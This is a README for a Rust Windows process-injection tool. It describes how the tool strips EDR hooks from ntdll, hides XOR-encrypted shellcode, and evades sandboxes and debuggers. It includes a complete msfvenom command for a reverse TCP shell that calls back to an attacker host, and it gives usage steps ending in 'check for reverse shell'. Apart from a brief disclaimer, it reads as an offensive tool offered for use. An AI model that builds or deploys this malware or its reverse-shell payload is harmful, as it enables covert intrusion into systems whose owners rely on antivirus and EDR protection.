# Rust Process Injector (NTDLL Unhooking + XOR Shellcode)

A stealthy Windows process injection tool written in Rust.  
It uses classic injection (`VirtualAllocEx` → `WriteProcessMemory` → `CreateRemoteThread`) after **removing EDR userland hooks** by overwriting the `.text` section of `ntdll.dll` with a clean copy from disk.

## Features

- **XOR‑encrypted shellcode** – payload is encrypted at compile time via `build.rs`  
- **NTDLL unhooking** – restores a fresh `ntdll.dll` to bypass AV/EDR inline hooks  
- **Sandbox evasion** – waits for 3 mouse clicks before executing (defeats automated analysis)  
- **Anti‑debug** – checks `IsDebuggerPresent()`  
- **Process discovery** – searches for a target process by name (default: `notepad.exe`)  
- **Classic injection** – `VirtualAllocEx` (RWX), `WriteProcessMemory`, `CreateRemoteThread`  
- **Modular Rust code** – clean separation of concerns, easy to extend  

## Evasion Techniques

| Technique | Implementation |
|-----------|----------------|
| **NTDLL unhooking** | `unhook.rs` parses PE on‑disk, remaps `.text` over hooked copy |
| **Compile‑time encryption** | `build.rs` XOR‑encrypts `shellcode.bin` → `payload.rs` |
| **String obfuscation** | `obfstr` crate hides target process name & DLL path |
| **User interaction** | Requires 3 mouse clicks via `GetAsyncKeyState` |
| **Debugger detection** | Exits if `IsDebuggerPresent` returns true |

## Building

### Prerequisites
- Rust toolchain (MSVC or MinGW)  
- Windows SDK (for `signtool` if you want to sign)  
- (For cross‑compilation on Kali) `mingw-w64` and `x86_64‑pc‑windows‑gnu` target

### Steps

1. **Place your raw shellcode**  
   Save your payload as `shellcode.bin` in the project root.  
   Example with msfvenom (for testing only):
   ```bash
   msfvenom -p windows/x64/exec CMD=calc.exe -f raw -o shellcode.bin
   ```
   or
   ```bash
   msfvenom -p windows/x64/shell_reverse_tcp LHOST=192.168.1.100 LPORT=4444 -e x64/xor -i 5 -f raw -o shellcode.bin
   ```
2. **Build**
   ```bash
   cargo build --release --target x86_64-pc-windows-msvc   # on Windows
   # or cross-compile from Linux:
   cargo build --release --target x86_64-pc-windows-gnu
   ```
3. The binary will be at `target/<target>/release/injector.exe`.


## Note
* If `shellcode.bin` is missing, `build.rs` generates a dummy NOP sled (512 bytes of `0x90`).
* The XOR key is randomized at each build, so the same shellcode produces a different encrypted array.


## Usage
1. Ensure the target process (e.g., notepad.exe) is running.
2. Run `injector.exe`
3. Click the mouse 3 times anywhere on the screen. (A sorry excuse for interaction)
4. Check for reverse shell or calculator.


## Configuration
One can change the process where they want to inject into. Simply replace `notepad.exe` with your preferred process.
```rust
let process_name = obfstr::obfstr!("notepad.exe").to_string();
```

## Disclaimer
This project is for educational purposes and authorized security testing only.
Misuse of this software can violate laws and result in severe penalties.
The author assumes no liability for any illegal use.

## License
This project is provided as‑is, without any license. Use at your own risk.
